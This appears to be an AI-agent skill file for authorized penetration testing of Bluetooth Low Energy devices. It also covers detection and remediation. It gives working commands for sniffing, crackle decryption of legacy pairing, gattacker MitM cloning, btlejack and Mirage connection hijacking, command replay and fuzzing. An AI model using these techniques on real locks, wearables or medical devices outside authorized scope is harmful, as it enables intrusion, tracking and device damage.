---
name: godmode-bluetooth-ble
description: "Bluetooth Low Energy (BLE/4.x–5.x) offensive testing: GATT service/characteristic enumeration, pairing/bonding security-mode analysis and Just-Works/legacy downgrade, passive and active connection sniffing (Sniffle on TI CC1352/CC26x2, nRF52840 nRF Sniffer, Ubertooth, btlejack on nRF51/micro:bit), MitM relay and GATT proxying (gattacker/btlejack), replay of unencrypted writes, known/weak-key (TK=000000, LE Legacy) decryption, and link-layer fuzzing (SweynTooth class). Covers address/RPA handling, IRK, and reconnection (BLESA) spoofing. Load when assessing a BLE peripheral (lock, wearable, medical/IoT device, beacon) or app's GATT security, sniffing a BLE link, or MitM-ing a BLE device."
version: "1.2.0"
last_verified: "2026-12-25"
category: wireless
surface: "Bluetooth Low Energy (BLE) peripherals and central apps"
severity: high
difficulty: intermediate
triggers:
  - "ble hacking"
  - "bluetooth low energy"
  - "gatt enumeration"
  - "ble sniffing"
  - "sniffle"
  - "btlejack"
  - "gattacker"
  - "ble mitm"
  - "bluetooth pairing downgrade"
tags:
  - bluetooth
  - ble
  - gatt
  - iot
  - mitm
  - sniffing
mitre:
  - T1557
  - T1040
  - T1200
cwe:
  - CWE-294
  - CWE-327
  - CWE-862
owasp:
  - "WSTG-CRYP-01"
tools:
  - sniffle
  - nrf-sniffer
  - btlejack
  - gattacker
  - bleak
  - bettercap
  - ubertooth
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-bluetooth-classic
  - godmode-zigbee-thread-matter
authorization: required
sources:
  - title: "Sniffle — BLE 5 / 4.x sniffer for TI CC1352/CC26x2 (NCC Group)"
    url: "https://github.com/nccgroup/Sniffle"
    kind: tool
  - title: "btlejack — BLE swiss-army knife (sniff/jam/hijack)"
    url: "https://github.com/virtualabs/btlejack"
    kind: tool
  - title: "gattacker — BLE MitM / GATT proxy"
    url: "https://github.com/securing/gattacker"
    kind: tool
  - title: "Nordic nRF Sniffer for Bluetooth LE"
    url: "https://www.nordicsemi.com/Products/Development-tools/nRF-Sniffer-for-Bluetooth-LE"
    kind: docs
  - title: "Ubertooth One (Great Scott Gadgets)"
    url: "https://github.com/greatscottgadgets/ubertooth"
    kind: tool
  - title: "SweynTooth: BLE link-layer vulnerabilities (ASSET Group)"
    url: "https://asset-group.github.io/disclosures/sweyntooth/"
    date: "2020-02"
    kind: research
  - title: "BSAM — Bluetooth Security Assessment Methodology (Tarlogic)"
    url: "https://tarlogic.com/bsam/"
    kind: standard
  - title: "BLESA: Spoofing Attacks against Reconnections in BLE (WOOT 2020)"
    url: "https://www.usenix.org/system/files/woot20-paper-wu.pdf"
    date: "2020-08"
    kind: research
  - title: "Mirage — wireless (BLE/Zigbee/BR-EDR) attack framework incl. InjectaBLE (Cayre)"
    url: "https://github.com/RCayre/mirage"
    kind: tool
  - title: "Breaking Secure Pairing of BLE Using Downgrade Attacks (USENIX Security 2020, Zhang et al.)"
    url: "https://www.usenix.org/conference/usenixsecurity20/presentation/zhang-yue"
    date: "2020-08"
    kind: research
  - title: "crackle — crack/decrypt BLE Legacy pairing (Mike Ryan)"
    url: "https://github.com/mikeryan/crackle"
    kind: tool
  - title: "btlejack README (-t hijack, -j jam, -x export format)"
    url: "https://github.com/virtualabs/btlejack/blob/master/README.rst"
    kind: tool
  - title: "Mirage ble_sniff module source (ButteRFly HIJACKING/MITMING options)"
    url: "https://github.com/RCayre/mirage/blob/master/mirage/modules/ble_sniff.py"
    kind: tool
---

# Bluetooth Low Energy (BLE) — Offensive Testing

BLE is everywhere low-power IoT lives: smart locks, wearables, medical devices, industrial sensors, beacons. Its security model is deceptively weak in the field — most products pair with **Just Works** (no MitM protection), expose sensitive functionality over **unauthenticated GATT characteristics**, and roll their own app-layer "encryption" on top of an open link. The craft is in enumerating the GATT tree, understanding the pairing/bonding mode actually negotiated, and then sniffing, replaying, or MitM-ing the link.

> **Authorization:** Sniffing and especially transmitting/MitM-ing BLE affects real devices (locks, medical equipment) and the 2.4 GHz band shared by bystanders. Only test devices in a written, authorized scope — ideally in RF isolation. Never interfere with a safety/medical device outside a controlled lab. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Enumerate** the peripheral: scan advertisements, connect, walk the full GATT tree (services → characteristics → descriptors), note read/write/notify/indicate properties and which require authentication/encryption.
2. **Determine pairing/bonding**: does it pair at all? LE Legacy vs LE Secure Connections? Just Works vs Passkey/OOB? Is bonding stored? This decides whether sniffing yields plaintext.
3. **Sniff**: capture advertising + the connection. If pairing is sniffed (LE Legacy), derive keys and decrypt; if LESC, you need active MitM or app-layer attacks.
4. **Attack app layer**: replay writes to "command" characteristics, fuzz malformed values, test for missing authN on sensitive ops (unlock, firmware, config).
5. **MitM** with a clone (gattacker/btlejack) to observe and tamper live if the app enforces no transport auth.
6. **Prove impact safely** (trigger one benign device action / read one protected value) and report.

---

## Reconnaissance & GATT Enumeration

```bash
# Scan advertisements (address, name, RSSI, service UUIDs, flags)
sudo bluetoothctl                 # scan on; or:
sudo hcitool lescan --duplicates
bettercap -eval "ble.recon on; ble.show"    # periodic enum view

# Full GATT walk with Python/bleak (cross-platform, scriptable)
python3 - <<'PY'
import asyncio
from bleak import BleakClient, BleakScanner
async def main():
    d = await BleakScanner.find_device_by_address("AA:BB:CC:DD:EE:FF", timeout=15)
    async with BleakClient(d) as c:
        for s in c.services:
            print("SVC", s.uuid)
            for ch in s.characteristics:
                print("  CHR", ch.uuid, ch.properties)
                for de in ch.descriptors:
                    print("    DSC", de.uuid)
asyncio.run(main())
PY
# nRF Connect (mobile/desktop) is the fastest interactive GATT explorer.
```

For each characteristic record: **properties** (read/write/write-no-response/notify/indicate), and whether access returns "Insufficient Authentication/Encryption" (security-gated) or just works (unauthenticated — high value).

### Address types (critical for tracking/sniffing)

- **Public** / **Static random**: stable, trivially trackable.
- **Resolvable Private Address (RPA)**: rotates; resolvable only with the **IRK**. If you can extract/learn the IRK (e.g., from a companion app or a prior bond), Sniffle can auto-resolve the RPA and follow the device.
- **Non-resolvable random**: rotates, not linkable.

---

## Pairing / Bonding Analysis & Downgrade

BLE security depends entirely on the **pairing method** negotiated:

| Method | MitM protection | Sniff-to-decrypt (LE Legacy) |
|---|---|---|
| **Just Works** | None | Yes — keys derivable from sniffed pairing |
| **Passkey Entry** | Yes (if LESC) | LESC: no; Legacy: weak |
| **OOB** | Yes | Depends on OOB channel |
| **LE Secure Connections (ECDH)** | Yes | No — ECDH defeats passive sniff |

- **LE Legacy pairing** derives the LTK from a **Temporary Key (TK)**. For Just Works the **TK = 0** (`000000`), so a sniffed legacy pairing is fully decryptable (crackle does exactly this). Passkey-Entry legacy TK is a 6-digit value — brute-forceable offline from the sniffed pairing.
- **LESC** uses ECDH (P-256) → passive sniffing can't recover keys; you need active MitM or to abuse the app layer.
- **Downgrade**: a MitM can advertise reduced capabilities (no SC, IO=NoInputNoOutput) to coerce **Just Works** / **LE Legacy**. Test whether the peripheral accepts a weaker pairing than it supports.

```bash
# crackle: recover LTK/decrypt from a sniffed LE Legacy pairing PCAP
crackle -i ble-pairing.pcap -o decrypted.pcap
```

---

## Sniffing — hardware & capture

Choose hardware by target BLE version and whether you must follow channel hops:

| Tool | Hardware | Notes |
|---|---|---|
| **Sniffle** | TI CC1352/CC26x2 (SONOFF, CatSniffer) | BLE 4.x + **BLE 5** (2M/Coded PHY), RSSI/MAC filtering, PCAP, RPA resolution with IRK |
| **nRF Sniffer** | nRF52840 dongle | solid BLE 4.x/5 capture, Wireshark plugin |
| **btlejack** | nRF51822 / BBC micro:bit (x3 for multi-channel) | sniff, **jam**, and **hijack** existing connections |
| **Ubertooth One** | Ubertooth | older, BLE 4.x + BR/EDR survey; PCAP compatible |

```bash
# Sniffle: follow connections on a target, export PCAP
python3 sniff_receiver.py -s /dev/ttyACM0 -o capture.pcap -m AA:BB:CC:DD:EE:FF
# with IRK to resolve+follow an RPA device:
python3 sniff_receiver.py -s /dev/ttyACM0 -i <IRK-hex> -o capture.pcap

# nRF Sniffer -> Wireshark (extcap); pick the device in the toolbar dropdown

# btlejack: sniff new connections, or hijack an active one
btlejack -s                        # scan for existing connections (access addresses)
btlejack -f 0x9c68fd30 -t          # follow + hijack a connection (-x only selects the pcap export format)
btlejack -c AA:BB:CC:DD:EE:FF      # sniff connections to a device
```

Open captures in Wireshark; if you caught an LE Legacy pairing, run `crackle` to decrypt.

---

## MitM & Active Attacks

### GATT clone/proxy MitM (gattacker, btlejack)

```bash
# gattacker: scan + dump the real peripheral's GATT, then re-advertise a clone
node scan.js                       # discover, save advertisement + services JSON
node ws-slave.js                   # (central side to the real device)
node advertise.js -a devices/AA-BB-CC-DD-EE-FF  # clone advertises to the victim central
# traffic now flows victim-central <-> clone <-> real-peripheral; inspect/modify in between
```

Works when the app enforces **no transport authentication** (the common case). You see and can tamper with every GATT read/write. btlejack can additionally **hijack** an existing connection (take over the central role mid-session) and jam to force reconnects.

### Replay & unauthenticated writes

- Capture a legitimate write to a "command" characteristic (e.g., unlock, set-state), then **replay** it — if there's no nonce/counter/challenge, it re-executes. This is the single most common BLE IoT flaw.
- Write to sensitive characteristics directly (`bleak` `write_gatt_char`) to test for missing authN/authZ on config, firmware-update, or actuation endpoints.

### Known/weak-key decryption

- LE Legacy Just Works → TK=0 → `crackle` → decrypt everything.
- App-layer "encryption" with a **hardcoded/derivable key** (extract from the companion APK/firmware — see mobile/firmware skills) defeats the whole scheme; many products do this.

### Link-layer fuzzing (SweynTooth class)

Malformed LL/ATT PDUs crash or bypass security on vulnerable BLE SoCs (SweynTooth affected Cypress, NXP, Dialog, TI, Microchip, STMicro, Telink stacks → crashes, deadlocks, and security-bypass). Fuzz with the SweynTooth PoCs / custom nRF firmware against *lab* devices only — crashes can brick safety devices.

### Reconnection spoofing (BLESA)

BLESA abuses that reconnection authentication is optional/mishandled on some stacks: a spoofed peripheral can feed a central forged data on reconnect without re-authenticating. Test whether the central validates the peripheral on reconnection.

---

## Command Arsenal

Curated per-path subset below. The **exhaustive set** — the hardware→capability map, full GATT walks (gatttool/bleak/nRF Connect), Sniffle/nRF/btlejack/Mirage sniffing with BLE5 2M/Coded, `crackle` decryption, gattacker/Mirage MitM, btlejack/InjectaBLE hijack, replay, SweynTooth fuzzing, and BLESA tests — is in [`arsenal.md`](arsenal.md). **Match the sniffer to the target PHY or you capture nothing.**

```bash
# --- discover + address type (btmon shows pairing/adv/ATT live) ---
sudo bettercap -eval "ble.recon on; ble.show"        # peers + service UUIDs
sudo btmon &                                          # HCI trace: pairing method, security level

# --- GATT walk (bleak, cross-platform) ---
python3 ble_enum.py AA:BB:CC:DD:EE:FF                 # services/chars/props; flag unauth read/write

# --- sniff (choose by PHY) ---
python3 sniff_receiver.py -s /dev/ttyACM0 -o cap.pcap -m AA:BB:CC:DD:EE:FF   # Sniffle: 4.x+BLE5 2M/Coded
python3 sniff_receiver.py -s /dev/ttyACM0 -l -o cap.pcap                      #   ...-l = Coded/long-range
btlejack -c AA:BB:CC:DD:EE:FF                         # nRF51/micro:bit, 1M only

# --- LE Legacy captured? decrypt ---
crackle -i cap.pcap -o dec.pcap                        # TK=0 (Just Works) or brute 6-digit passkey

# --- MitM clone / hijack / inject ---
node scan.js && node advertise.js -a devices/AA-BB-CC-DD-EE-FF   # gattacker GATT proxy
btlejack -f 0x9c68fd30 -t                             # hijack a live connection
sudo mirage ble_sniff INTERFACE=butterfly0 SNIFFING_MODE=newConnections TARGET=AA:BB:CC:DD:EE:FF HIJACKING_MASTER=yes   # InjectaBLE (ButteRFly nRF52840)

# --- replay a captured command write; test unauthenticated writes ---
```

**Required hardware:** Sniffle → TI CC1352/CC26x2 (SONOFF/CatSniffer); nRF Sniffer/Mirage → nRF52840; btlejack → nRF51822 or BBC micro:bit (×3 for full data-channel coverage); crackle/bleak/gattacker run on any BlueZ adapter. BLE 5 2M/Coded PHY needs Sniffle or nRF52840.

## Bypass Playbook & OPSEC

The pairing method negotiated decides everything. The **full mapping** — Just Works/Legacy vs LESC, capability-reduction downgrade, Android BLE-framework downgrade (USENIX '20), re-pairing attacks (NDSS 2026), app-layer-crypto defeat, RPA/IRK tracking, channel-hop/PHY capture, BLESA, jam-to-recapture — is in [`bypasses.md`](bypasses.md). Headline:

| Control | Defeated? | Your move |
|---|---|---|
| **Just Works / LE Legacy** | **Yes** | sniff pairing → `crackle` (TK=0 or brute passkey) → full decrypt |
| **LE Secure Connections (ECDH)** | not passively | don't attack the crypto — active MitM clone or app-layer replay |
| **Capability-based MitM protection** | often | advertise `IO=NoInputNoOutput`/no-SC to **coerce Just Works**; test downgrade acceptance |
| **App-layer "encryption" over open link** | usually | hardcoded/derivable key (from APK/firmware), or no-nonce → **replay** |
| **RPA address rotation** | with IRK | obtain IRK (prior bond/app backup) → Sniffle auto-resolves + follows |
| **Reconnection trust (BLESA)** | if unvalidated | clone + forced reconnect feeds forged data without re-auth |

**OPSEC:** MitM/jam/hijack/inject transmit on 2.4 GHz (regulated, disrupts bystanders — get active techniques in writing). **SweynTooth fuzzing bricks devices — lab only.** Safe-PoC ceiling: read one gated value, replay one benign command on a lab device, or show a decrypted PCAP; never actuate a real lock/medical device beyond the minimal authorized demo.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **Just-Works + unauthenticated GATT replay** | most BLE IoT (locks, wearables, beacons) | #1 real-world finding; capture + replay command writes |
| 2023-12 | **CVE-2023-45866 "Hi, My Name Is Keyboard"** (BR/EDR+HID; BLE-adjacent) | BlueZ/Android/macOS/iOS HID hosts | unauthenticated peripheral-role HID device → keystroke injection; also covered in `godmode-bluetooth-classic`. Mitigate `ClassicBondedOnly=true` |
| 2026 class | **BLE re-pairing attacks** (unauth re-pairing / security downgrade) | BLE centrals/peripherals | NDSS 2026 research; standard-compliant "hardened re-pairing" defense — test for it |
| 2021 | **InjectaBLE** (Cayre et al.) | active BLE connections | inject arbitrary LL packets into an established connection → hijack/MitM; implemented in **Mirage** (nRF52840 ButteRFly) |
| 2020-08 | **BLESA** reconnection spoofing | centrals that skip reconnect auth (incl. some OS stacks) | forge peripheral data on reconnect (WOOT '20) |
| 2020-08 | **BLE pairing downgrade** (Zhang et al., USENIX Sec '20) | Android BLE framework / apps | force security-level downgrade; all Android BLE apps shown subject |
| 2020-02 | **SweynTooth** family (12+ CVEs across SoC vendors) | Cypress/NXP/Dialog/TI/Telink/STM BLE stacks | LL-PDU fuzzing → crash/deadlock/security bypass; lab-only |
| ongoing | **BLE 5 Coded/2M PHY sniffing** | BLE 5 devices | needs Sniffle/nRF52840; older sniffers (Ubertooth/nRF51/btlejack) miss these PHYs |

Confirm SweynTooth/other CVE numbers and affected chip/firmware against the vendor advisory before citing specifics. CVE-2023-45866 is primarily a BR/EDR HID issue (see `godmode-bluetooth-classic`) but is listed here because many BLE combo devices expose the same HID host.

---

## Proving Impact (Safe PoC)

- **Read** one protected/sensitive value that should have required authentication (e.g., a config or token characteristic returning data without pairing).
- **Replay** a single benign command on a lab/authorized device (e.g., a status-toggle, not an irreversible unlock of a production lock) and capture before/after state.
- For sniffing, show a decrypted PCAP (via `crackle`) of an LE Legacy session containing an app command.
- Never brick a device with fuzzing outside a lab; never actuate a real lock/medical device beyond the minimal authorized demonstration.

## Detection / Defender View

- **RF/BLE monitoring**: enterprise BLE/IoT security sensors flag **cloned advertisements** (two devices, same address/name), **connection hijacks** (access-address reuse, sudden supervision-timeout resets), and **jamming** (btlejack/InjectaBLE cause reconnect storms).
- **On-device**: a peripheral can log unexpected pairing attempts, repeated failed authentications, and reconnections from changed peer characteristics; centrals can detect peripherals that fail reconnection authentication (BLESA defense).
- **Anomalies**: GATT writes to command characteristics from an unexpected central, pairing method downgrades (SC→Legacy, higher IO→NoInputNoOutput), and bursts of malformed LL PDUs (SweynTooth fuzzing).

## Remediation

- **Mandate LE Secure Connections (LESC, ECDH)** and reject LE Legacy; require **MitM protection** (Passkey/OOB), never Just Works, for any sensitive function.
- **Gate every sensitive characteristic** behind encryption + authentication (`Insufficient Authentication` on unbonded access); never expose actuation/config/firmware on unauthenticated GATT.
- **Application-layer defense in depth**: per-session keys, nonces/monotonic counters and challenge-response on commands so sniffed writes can't be replayed; never ship hardcoded/derivable app keys.
- **Use RPA with a protected IRK**; rotate addresses to limit tracking.
- **Validate the peer on reconnection** (BLESA fix) and keep SoC BLE stack firmware patched (SweynTooth and successors).
- Fuzz-test firmware (link-layer and ATT) in the SDLC.

## Engagement Cheatsheet

```bash
# 1. discover + GATT walk
sudo hcitool lescan --duplicates; python3 ble_enum.py AA:BB:CC:DD:EE:FF   # bleak walk
# 2. sniff (BLE5-capable)
python3 sniff_receiver.py -s /dev/ttyACM0 -o cap.pcap -m AA:BB:CC:DD:EE:FF
# 3. if LE Legacy pairing captured -> decrypt
crackle -i cap.pcap -o dec.pcap
# 4. MitM / clone
node scan.js && node advertise.js -a devices/AA-BB-...; # gattacker
btlejack -c AA:BB:CC:DD:EE:FF                            # or btlejack hijack
# 5. replay a captured command write; test unauthenticated writes; report
```

## Pitfalls & OPSEC

- **Match hardware to PHY**: BLE 5 (2M / Coded/Long-Range PHY) is invisible to old Ubertooth/nRF51 sniffers — use Sniffle or nRF52840.
- **Channel hopping**: a single sniffer may lose the connection on fast hops; btlejack can use 3 micro:bits to cover all data channels; Sniffle follows hops on supported hardware.
- **LESC defeats passive sniffing** — don't waste time trying to crack an ECDH session; pivot to active MitM or the app layer.
- **Fuzzing bricks devices**: SweynTooth-class crashes can permanently hang safety/medical devices — lab-only, never on production/worn devices.
- **2.4 GHz is crowded**: Wi-Fi/Zigbee/other BLE interference causes dropped captures and false negatives; retry and isolate.
- **Legality**: MitM, jamming, and hijacking transmit — regulated; confirm RF/legal scope before any active step.

## Key References

- CWE-294 (capture-replay), CWE-327 (broken crypto), CWE-862 (missing authorization); ATT&CK T1557 (AiTM), T1040 (Network Sniffing), T1200 (Hardware Additions).
- Sniffle — https://github.com/nccgroup/Sniffle ; btlejack — https://github.com/virtualabs/btlejack ; gattacker — https://github.com/securing/gattacker
- nRF Sniffer — https://www.nordicsemi.com/Products/Development-tools/nRF-Sniffer-for-Bluetooth-LE ; Ubertooth — https://github.com/greatscottgadgets/ubertooth
- SweynTooth — https://asset-group.github.io/disclosures/sweyntooth/ ; BLESA — https://www.usenix.org/system/files/woot20-paper-wu.pdf
- Mirage / InjectaBLE — https://github.com/RCayre/mirage ; crackle — https://github.com/mikeryan/crackle
- BLE downgrade (Zhang et al., USENIX Sec '20) — https://www.usenix.org/conference/usenixsecurity20/presentation/zhang-yue
- BSAM methodology — https://tarlogic.com/bsam/
- Full command arsenal: [`arsenal.md`](arsenal.md) · Defense bypass & OPSEC: [`bypasses.md`](bypasses.md)
- btlejack README (-t hijack, -j jam, -x export format) — https://github.com/virtualabs/btlejack/blob/master/README.rst
- Mirage ble_sniff module source (ButteRFly HIJACKING/MITMING options) — https://github.com/RCayre/mirage/blob/master/mirage/modules/ble_sniff.py
